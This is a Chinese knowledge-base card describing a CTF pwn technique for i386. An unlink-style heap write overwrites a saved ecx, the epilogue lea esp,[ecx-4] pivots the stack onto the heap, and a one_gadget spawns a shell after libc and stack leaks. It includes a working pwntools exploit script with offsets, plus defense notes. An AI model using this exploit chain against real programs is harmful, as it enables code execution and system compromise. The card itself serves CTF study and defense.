---
id: binary-pwn-rop-unlink-write-saved-ecx-lea-esp-pivot-heap-onegadget
title: i386 堆节点 unlink 式双地址任意写：覆盖栈上保存的 ecx，借尾声 lea esp,[ecx-4] 栈迁到堆，retn 弹 one_gadget（两次任意读 leak libc/environ）
type: scenario
domain: binary
path: binary/pwn/rop
technique: i386-unlink-arbitrary-write-saved-ecx-lea-esp-ecx-4-heap-pivot-onegadget
tags:
- pwn
- i386
- arbitrary-write
- unlink
- stack-pivot
- one-gadget
- ecx
- lea-esp
- heap
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T22:48:03+08:00'
  notes: '已对照原文与配图核对：unlink 式写 v8=v7[3]; v9=v7[2]; *(v8+8)=v9; *(v9+12)=v8（图 01）、main 尾声 mov ecx,[ebp+var_4]; leave; lea esp,[ecx-4]; retn（图 02）、PoC 中 134520860=0x804A01C GOT puts 项、两次 leak、environ 读栈、target_stack=stack-184、p32(one)*2+p32(heap+4)+p32(target_stack-8)、one=libc.address+0x3a819 均与原文一致；已删除原文未出现的提示串 node now: 表述。未在本地复现。出处：xz.aliyun.com/news/2951（CTF 题解 hack 一题）。'
url: /docs/binary/pwn/rop/binary-pwn-rop-unlink-write-saved-ecx-lea-esp-pivot-heap-onegadget/
draft: false
kb_aliases:
- lea esp,[ecx-4] 借保存 ecx 栈迁移
- unlink 式双地址任意写
- 堆节点任意写 one_gadget
- 任意地址读 leak environ 栈地址
- 覆盖栈上保存的 ecx 栈迁移
---

## 一句话结论

i386 CTF pwn：程序给一个两次机会的「任意地址读」和一个类似 unlink 的任意写——往堆节点写 4 个 dword 后执行 `v8=v7[3]; v9=v7[2]; *(_DWORD*)(v8+8)=v9; *(_DWORD*)(v9+12)=v8;`（要求两个地址都可写）。先用任意读泄 GOT 的 puts 得 libc 基址、再读 `environ` 得栈地址；主函数尾声是 `mov ecx,[ebp+var_4]; leave; lea esp,[ecx-4]; retn`（esp 取栈上保存的 ecx，不是标准的 ebp 恢复）；用 unlink 写把该 ecx 槽覆盖成 `heap+4`、堆节点前两 dword 放 one_gadget → `ecx=heap+4` → `esp=heap` → `retn` 弹 `[heap]` = one_gadget 拿 shell。

## 原理

- **写原语（unlink 语义）**：反编译为 `v8 = v7[3]; v9 = v7[2]; *(_DWORD *)(v8 + 8) = v9; *(_DWORD *)(v9 + 12) = v8;`（原文图 01）。与 glibc unlink 的 fd/bk（+8/+12）布局同构：要写地址 T 为值 X，设 `v8 = T-8`、`v9 = X` → `[T] = X`，副作用 `[X+12] = T-8`；所以要求 X+12 也可写（原文「需要一个类似 unlink 的行为，需要两个地址都可写」）。
- **读原语**：程序提供两次 leak（`Besides you can have two chances to leak, input address:`）：输入地址即回读 4 字节。第一次给 GOT 里 puts 项地址（原文用 134520860 = 0x804A01C）→ 读回 puts 真实地址，`libc.address = puts - libc.sym["puts"]`；第二次给 `environ` 地址 → 读回栈上 environ 值即栈地址 `stack`。
- **节点地址泄漏**：程序打印 `The address of the node is 0x…`（堆上节点地址 `heap`）并随后接收对该节点 4 个 dword（`v7[0..3]`）的写入。
- **尾声栈迁移**：main 的 retn 前不是标准恢复，而是 `mov ecx, [ebp+var_4]; leave; lea esp, [ecx-4]; retn`（原文图 02）。`leave` 之后 esp 又被 `lea esp,[ecx-4]` 改写为「栈上保存的 ecx − 4」，`retn` 再从那里弹返回地址。所以只要覆盖 `[ebp+var_4]` 这个槽，就能在 retn 时任意迁移栈。
- **payload 布局**：`p32(one)*2 + p32(heap+4) + p32(target_stack - 8)`，其中 `target_stack = stack - 184`（environ 值到 `[ebp+var_4]` 的偏移）：
  - `v7[0] = v7[1] = one`（one_gadget 地址，供迁移后的 retn 从 heap[0] 弹）；
  - `v9 = v7[2] = heap+4`，`v8 = v7[3] = target_stack-8`；
  - `[v8+8] = [target_stack] = v9 = heap+4`（把保存的 ecx 改成 heap+4）；副作用 `[v9+12] = [heap+16] = v8`；
  - 返回：`ecx = [ebp+var_4] = heap+4` → `lea esp,[ecx-4]` = heap → `retn` 弹出 `[heap] = one_gadget`（原文 `libc.address + 0x3a819`）→ getshell。
- **为什么可行**：No PIE 让 GOT 固定可直读；libc 已知且 offset 算得出 one_gadget；尾声非标准 ecx 间接恢复让「栈上某个 4 字节槽」成为迁移支点，而 unlink 写恰好能覆盖它；堆节点本身可控且地址泄漏，正好当假栈。

## 触发条件

- i386、No PIE（GOT 固定地址可直接读）、libc 版本已知；程序有「任意地址读（≥2 次 leak）」与「两地址都可写的 unlink 式任意写」。
- 函数尾声用「从栈上槽取 ecx 再 `lea esp,[ecx-4]`」恢复/设置 esp（而非 `leave; ret` 标准形式），且该槽可被任意写覆盖。
- 堆上节点地址泄漏且内容可写（迁移后 `[heap]` 放 one_gadget 并紧接着可用）。
- 有可用的 one_gadget（i386 libc 2.23 如 0x3a819，按目标 libc 版本调）。

## 利用步骤

1. 第一次 leak：送 GOT 的 puts 项地址 → 读回 puts 地址 → `libc.address = puts - libc.sym["puts"]`，`one = libc.address + 0x3a819`。
2. 第二次 leak：送 `environ` 地址 → 读回栈地址 `stack`，`target_stack = stack - 184`。
3. 读 `The address of the node is 0x…` 得 `heap`；随后送 `p32(one)*2 + p32(heap+4) + p32(target_stack - 8)`。
4. 程序执行 unlink 写：`[target_stack] = heap+4`、`[heap+16] = target_stack-8`；随后 main 返回：`mov ecx,[ebp+var_4]`（= heap+4）→ `lea esp,[ecx-4]`（= heap）→ `retn` 弹 `[heap]` = one_gadget → shell。
5. 184 偏移与 libc 版本按目标二进制/环境调整。

## PoC

```python
from pwn import *
p = remote("<target>", 13375)
libc = ELF("libc6-i386_2.23-0ubuntu10_amd64.so")
p.recvuntil("input address: \n")
p.sendline("134520860")          # 第一次 leak：GOT 中 puts 项（0x804A01C）
p.recvuntil(", ")
puts = int(p.recv(10), 16)
libc.address = puts - libc.sym["puts"]
environ = libc.sym["environ"]; one = libc.address + 0x3a819
p.sendline(str(environ))         # 第二次 leak：environ -> 栈地址
p.recvuntil(", "); stack = int(p.recv(10), 16)
target_stack = stack - 184
p.recvuntil("The address of the node is ")
heap = int(p.recvuntil(",")[:-1], 16)
p.send(p32(one)*2 + p32(heap+4) + p32(target_stack - 8))
p.interactive()
```

```c
// 图 01：unlink 式任意写（fd@+8, bk@+12）
v8 = v7[3]; v9 = v7[2];
*(_DWORD *)(v8 + 8) = v9;
*(_DWORD *)(v9 + 12) = v8;
```

```asm
; 图 02：main 尾声
mov     ecx, [ebp+var_4]
leave
lea     esp, [ecx-4]
retn
```

## 变体与关联

- **同尾声 `lea esp,[ecx-4]` 栈迁移**：[[binary-pwn-stack-i386-signed-length-bypass-uninit-leak-ecx-stack-pivot-rop]]（靠有符号长度比较绕过 + 栈溢出覆盖 `[ebp-8]`→ecx）、[[binary-pwn-rop-bss-fake-stack-frame-ecx-indirect-jump-mprotect-shellcode]]（弹栈到 ecx 后 `jmp [ecx-4]` 迁到 BSS 假栈）。本卡区别：写原语是堆节点 unlink 式双地址任意写，落点是栈上保存的 ecx 槽，迁移目标是堆节点（heap）并直接 one_gadget。
- **unlink 类任意写**：glibc unlink / tcache stashing unlink 系列（heap 目录）——本卡是自定义堆节点（fd@+8、bk@+12）的 unlink 语义。
- **one_gadget 约束**：libc 2.23 i386 0x3a819 等需按目标 libc 版本与寄存器/栈约束选。
- **64 位变体**：找 `lea rsp,[reg-x]` / `mov rsp,reg` 类非标准尾声或 `xchg rsp,rax` 之类的迁移点。
- **边界**：需 No PIE 才能直读 GOT；需要堆地址泄漏；两个被写地址都要可写。

## 检测与防御

- **编译/源码**：用标准 prologue/epilogue（`leave; ret` 或 `pop ebp; ret`），别用「从栈槽取寄存器再 `lea esp,[reg-x]`」的方式恢复 esp；开 PIE 让 GOT/代码地址不可预知；提供任意地址读以外的泄露渠道要克制。
- **容器/节点操作**：摘链/删除节点时做 unlink 校验（`FD->bk == P && BK->fd == P` 或指针边界检查），或改用静态数组/索引表等无指针结构；避免让用户直接写节点内嵌指针。
- **数据面**：敏感地址（environ、GOT 等）不必对业务可读；任意地址读接口不得暴露。
- **检测（题目/靶场元层面）**：此类题属于 CTF 手法，真实系统侧以「内存破坏类 CVE 的缓解」为主（ASLR/PIE/CFI、堆指针完整性）。
